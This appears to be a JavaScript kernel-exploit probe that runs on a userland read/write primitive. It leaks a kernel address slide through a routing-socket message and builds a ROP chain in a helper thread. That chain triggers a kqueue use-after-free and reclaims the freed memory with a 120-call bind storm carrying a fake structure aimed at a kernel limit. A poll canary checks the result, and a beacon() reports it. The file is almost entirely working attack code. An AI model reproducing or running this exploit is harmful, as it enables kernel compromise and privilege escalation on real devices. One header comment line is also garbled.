// probe431 — same-thread bind storm reclaim + corrected 0x401 canary.
//
// probe430 (30 binds on the main thread right after close) produced no write:
// poll(pfds,0x401,0) returned 0, while a failed poll would return -1 as the
// bind calls do. The remaining explanations are (1) cross-type malloc-zone
// segregation (hook = M_KQUEUE, bind = M_SONAME) or (2) per-CPU magazine /
// migration timing.
//
// This probe closes the timing hole: a helper thread does arm -> close ->
// 100-call bind(104) storm on the SAME thread, so close and storm are
// adjacent syscalls on the same CPU. The storm keeps reclaiming freed hooks
// adjacent syscalls on one CPU. The canary is the valid
// poll(pfds, 0x401, 0): EINVAL only when nfds > maxfilesperproc.
//
// If this still returns 0/0, cross-type hook reclaim is dead (type-segregated
// malloc), and the 64/64 armD oracle was the knote path, not the hook path.
//
// Rounds: 0 sockets/kqueues | 1 RTM leak | 2 calibrate + baseline |
//         3 spawn storm helper + wait | 4 poll | 5 late poll
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, bind: 104, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 600, F = 125, BASE_NS = 100000, CAL_NS = 200000, SA_LEN = 104;
const P435_SCG = 0xffffffff83b5c310n, P435_RET180 = 0xffffffff80d08650n;
const P435_THUNK0 = 0xffffffff80472868n, P435_MAXF0 = 0xffffffff83b60428n;
let ch = 0, chF = 0, tsArr = 0, tsFLong = 0, sa = 0, opt = 0, rtmts = 0, sleep100 = 0, pfds = 0, clk0 = 0, clk1 = 0;
let hst = 0, hparam = 0, htl = 0, hct = 0, hpt = 0, hslot = 0, hslot2 = 0;
let kqA = -1, kqC = -1, kqF = -1, rtmFd = -1, bsock = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P435_SLIDE = 0n, rtmRecv = -2;
let basePoll = -2, postPoll = -2, postErr = -1, latePoll = -2, lateErr = -1;
let helperRet = -2;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildFakeSa() {
  const thunk = P435_THUNK0 + P435_SLIDE;
  const target = P435_MAXF0 + P435_SLIDE;
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write16(sa + 0x50, 1);       // ta_pending = write value
  write64(sa + 0x58, thunk);   // ta_func
  write64(sa + 0x60, target);  // ta_context
}
function buildHelper(t, thrNew) {
  const hH = hst + 0x400;
  const hb = [];
  const B = (x) => hb.push(x);
  B(t.pop_rax); B(t.ret);
  // armF: kevent(kqF, chF, F, 0,0,0)
  B(t.pop_rax); B(SYS.kevent);
  B(t.pop_rdi); B(kqF);
  B(t.pop_rsi); B(chF);
  B(t.pop_rdx); B(F);
  B(t.pop_rcx); B(0);
  B(t.pop_r8); B(0);
  B(t.pop_r9); B(0);
  B(t.syscall_wrapper);
  B(t.pop_rdi); B(hslot); B(t.store_rax);
  // armA: kevent(kqC, ch, K, 0,0,0)
  B(t.pop_rax); B(SYS.kevent);
  B(t.pop_rdi); B(kqC);
  B(t.pop_rsi); B(ch);
  B(t.pop_rdx); B(K);
  B(t.pop_rcx); B(0);
  B(t.pop_r8); B(0);
  B(t.pop_r9); B(0);
  B(t.syscall_wrapper);
  B(t.pop_rdi); B(hslot); B(t.store_rax);
  // close(kqC)
  B(t.pop_rax); B(SYS.close);
  B(t.pop_rdi); B(kqC);
  B(t.syscall_wrapper);
  B(t.pop_rdi); B(hslot2); B(t.store_rax);
  // close(kqF) flush
  B(t.pop_rax); B(SYS.close);
  B(t.pop_rdi); B(kqF);
  B(t.syscall_wrapper);
  B(t.pop_rdi); B(hslot2); B(t.store_rax);
  // bind storm loop
  const loop = hb.length;
  for (let k = 0; k < 120; k++) {
    B(t.pop_rax); B(SYS.bind);
    B(t.pop_rdi); B(bsock);
    B(t.pop_rsi); B(sa);
    B(t.pop_rdx); B(SA_LEN);
    B(t.syscall_wrapper);
  }
  const spin = hb.length;
  B(t.pop_rsp); B(hH + spin * 8);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(hparam + 0x00, t.pop_rax);
  write64(hparam + 0x10, hst);
  write64(hparam + 0x18, 0x400);
  write64(hparam + 0x20, htl);
  write64(hparam + 0x30, hct);
  write64(hparam + 0x38, hpt);
  return thrNew;
}
function buildPfds() {
  for (let i = 0; i < 0x401; i++) { write32(pfds + i * 8, 0xffffffff); write32(pfds + i * 8 + 4, 0); }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chF = malloc(F * 0x20); tsFLong = malloc(16);
  sa = malloc(SA_LEN);
  opt = malloc(16); rtmts = malloc(16); sleep100 = malloc(16);
  pfds = malloc(0x401 * 8); clk0 = malloc(16); clk1 = malloc(16);
  hst = malloc(0x4000); hparam = malloc(0x68);
  htl = malloc(0x40); hct = malloc(8); hpt = malloc(8); hslot = malloc(8); hslot2 = malloc(8);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  setTs(tsFLong, 99, 0n);
  write64(sleep100, 0n); write64(sleep100 + 8, 100000000n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqF' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' },
      { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' },
      { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillCalib(); buildPfds();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    if (!leakOk) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    fillBurst(); fillkev(chF, F, 0x9000, tsFLong); buildFakeSa();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    buildHelper(t, thrNew);
    return [
      { address: thrNew, args: [hparam, 0x68], tag: 'helper' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep100, 0], tag: 'sleep' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) {
    buildPfds();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'postPoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'latePoll' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); kqF = num(v[3]); rtmFd = num(v[4]); bsock = num(v[5]);
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[4]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P435_SCG, s2 = b - P435_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P435_SLIDE = s1; leakOk = 1; } else leakOk = 0;
      beacon('P435L', `recv=${rtmRecv}|slide=0x${P435_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P435L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    basePoll = num(v[5]);
    beacon('P435CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}|basePoll=${basePoll}`);
    return false;
  }
  if (R === 3) {
    helperRet = num(v[1]);
    beacon('P435H', `helper=${helperRet}|K=${K}|F=${F}|binds=120|a=${aNs.toFixed(1)}|leak=${leakOk}|slide=0x${P435_SLIDE.toString(16)}`);
    return false;
  }
  if (R === 4) {
    postPoll = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) postErr = errnoAt(ep);
    let hs = -2, hs2 = -2;
    try { hs = read_uint32(read_memory(hslot, 4, 's'), 0); hs2 = read_uint32(read_memory(hslot2, 4, 's'), 0); } catch (x) {}
    beacon('P435P1', `postPoll=${postPoll}|errno=${postErr}|harm=${hs}|hclose=${hs2}`);
    return false;
  }
  latePoll = num(v[1]);
  const ep = v[2]; if (ep !== null && ep !== undefined) lateErr = errnoAt(ep);
  beacon('P435P2', `latePoll=${latePoll}|errno=${lateErr}`);
  return false;
}
function poc_finish() {
  beacon('P435', `slide=0x${P435_SLIDE.toString(16)}|leak=${leakOk}|a=${aNs.toFixed(1)}|base=${basePoll}|helper=${helperRet}|post=${postPoll}/${postErr}|late=${latePoll}/${lateErr}`);
}
